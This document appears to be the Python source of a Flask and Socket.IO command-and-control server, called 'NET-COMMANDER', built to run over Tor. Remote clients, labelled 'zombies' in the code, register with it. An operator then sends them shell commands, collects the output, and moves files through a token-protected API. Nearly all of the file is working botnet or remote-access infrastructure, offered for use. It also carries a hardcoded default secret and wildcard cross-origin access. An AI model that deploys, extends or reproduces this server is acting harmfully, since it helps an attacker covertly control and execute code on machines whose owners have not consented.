# server.py - (Stable Hub - English - Tor Edition - Secured)
from flask import Flask, request, jsonify, send_from_directory
from flask_socketio import SocketIO
from werkzeug.utils import secure_filename
from functools import wraps
from flask_cors import CORS  # Required for Web Client connection
import json
import os
import logging
import time

# --- CONFIGURATION & SECURITY ---
# [IMPORTANT] Change this to your own strong password
AUTH_TOKEN = "MY_SECRET_PASSWORD_123"

# Port configuration
SERVER_PORT = 46759
SERVER_HOST = '127.0.0.1'
# --------------------------------

# Reduce log noise from Werkzeug
logging.getLogger('werkzeug').setLevel(logging.ERROR)

app = Flask(__name__)
app.config['SECRET_KEY'] = 'secret_key_pass'

# --- CORS CONFIGURATION ---
# This allows the Web Client (index.html) to connect from your desktop 
# or via Port Forwarding without browser security blocks.
CORS(app, resources={r"/*": {
    "origins": "*",
    "allow_headers": ["Content-Type", "X-Auth-Token"],
    "methods": ["GET", "POST", "OPTIONS"]
}})

# --- FILE SYSTEM PATHS ---
# Using absolute paths to prevent 404 errors
BASE_DIR = os.path.dirname(os.path.abspath(__file__))
UPLOAD_FOLDER = os.path.join(BASE_DIR, 'server_files')

if not os.path.exists(UPLOAD_FOLDER):
    os.makedirs(UPLOAD_FOLDER)

app.config['UPLOAD_FOLDER'] = UPLOAD_FOLDER

# --- SOCKET IO SETUP ---
# cors_allowed_origins="*" is critical for connections over Tor/Network
socketio = SocketIO(app, cors_allowed_origins="*", async_mode='threading', max_http_buffer_size=100 * 1024 * 1024)

# --- DATA STORAGE ---
CLIENTS_FILE = os.path.join(BASE_DIR, 'clients.json')
clients_sid_map = {}     # Maps Client Name -> SocketID
persistent_clients = {}  # Stores info about all clients (even offline ones)
command_results = {}     # Stores command output temporarily

def load_clients():
    global persistent_clients
    if os.path.exists(CLIENTS_FILE):
        try:
            with open(CLIENTS_FILE, 'r') as f: 
                persistent_clients = json.load(f)
        except: 
            persistent_clients = {}

def save_clients():
    with open(CLIENTS_FILE, 'w') as f: 
        json.dump(persistent_clients, f, indent=2)

load_clients()

# --- SECURITY DECORATOR ---
def require_auth(f):
    """
    Checks for the 'X-Auth-Token' header in the request.
    If missing or incorrect, blocks the request.
    """
    @wraps(f)
    def decorated(*args, **kwargs):
        # 1. Handle Browser Preflight (OPTIONS)
        if request.method == 'OPTIONS':
            return jsonify({"status": "ok"}), 200

        # 2. Check Token in Header
        token = request.headers.get('X-Auth-Token')
        
        # 3. Check Token in URL (Optional backup)
        if not token:
            token = request.args.get('token')

        if token == AUTH_TOKEN:
            return f(*args, **kwargs)
        
        return jsonify({"error": "Unauthorized: Invalid Authentication Token"}), 401
    return decorated

# --- SOCKET.IO EVENTS (ZOMBIES) ---
# NOTE: We do NOT use @require_auth here so existing clients keep working.

@socketio.on('register')
def handle_register(data):
    name = data.get('name')
    if not name: return

    clients_sid_map[name] = request.sid
    # On Tor/Localhost, remote_addr might always be 127.0.0.1
    persistent_clients[name] = {
        "ip": request.remote_addr, 
        "platform": data.get('platform', 'Unknown'),
        "last_seen": time.time()
    }
    save_clients()
    print(f"[+] Client Online: {name}")

@socketio.on('disconnect')
def handle_disconnect():
    # Find client name by Socket ID
    name = next((n for n, s in clients_sid_map.items() if s == request.sid), None)
    if name:
        del clients_sid_map[name]
        print(f"[-] Client Offline: {name}")

@socketio.on('cmd_result')
def handle_result(data):
    client = data.get('client')
    output = data.get('output')
    cwd = data.get('cwd', '')
    command_results[client] = {'output': output, 'cwd': cwd}

# --- CONTROLLER API (PROTECTED) ---
# These endpoints allow you to control the server via Web or Python CLI.

@app.route('/api/clients', methods=['GET', 'OPTIONS'])
@require_auth
def get_clients_api():
    """Returns list of clients with online/offline status."""
    for name, info in persistent_clients.items():
        info['status'] = 'online' if name in clients_sid_map else 'offline'
    return jsonify(persistent_clients)

@app.route('/api/exec', methods=['POST', 'OPTIONS'])
@require_auth
def send_command():
    """Sends a command to a specific client via SocketIO."""
    data = request.json
    target = data.get('target')
    
    if target in clients_sid_map:
        command_results[target] = None  # Reset previous result
        socketio.emit('exec_cmd', data, room=clients_sid_map[target])
        return jsonify({"status": "sent"})
    
    return jsonify({"error": "Target is offline or not found"}), 404

@app.route('/api/get_output/<target>', methods=['GET', 'OPTIONS'])
@require_auth
def get_output(target):
    """Retrieves the output of the executed command."""
    if target in command_results and command_results[target] is not None:
        res = command_results[target]
        del command_results[target] # Clear after reading
        return jsonify({"status": "ready", "data": res})
    return jsonify({"status": "pending"})

@app.route('/upload', methods=['POST', 'OPTIONS'])
@require_auth
def upload_file():
    """Uploads a file to the server_files directory."""
    if 'file' not in request.files: 
        return "No file part", 400
    file = request.files['file']
    if file.filename == '': 
        return "No selected file", 400
    
    filename = secure_filename(file.filename)
    save_path = os.path.join(app.config['UPLOAD_FOLDER'], filename)
    
    try:
        file.save(save_path)
        return "Uploaded successfully", 200
    except Exception as e:
        return str(e), 500

@app.route('/download/<filename>')
def download_file(filename):
    """
    Serves files from server_files.
    This is left unprotected to allow hosting the index.html interface easily.
    """
    return send_from_directory(app.config['UPLOAD_FOLDER'], filename)

if __name__ == '__main__':
    print(f"{'='*50}")
    print(f" NET-COMMANDER SERVER RUNNING (SECURED)")
    print(f" Address: http://{SERVER_HOST}:{SERVER_PORT}")
    print(f" Auth Token: {AUTH_TOKEN}")
    print(f" Storage Path: {UPLOAD_FOLDER}")
    print(f"{'='*50}")
    
    # Run the server
    socketio.run(app, host=SERVER_HOST, port=SERVER_PORT)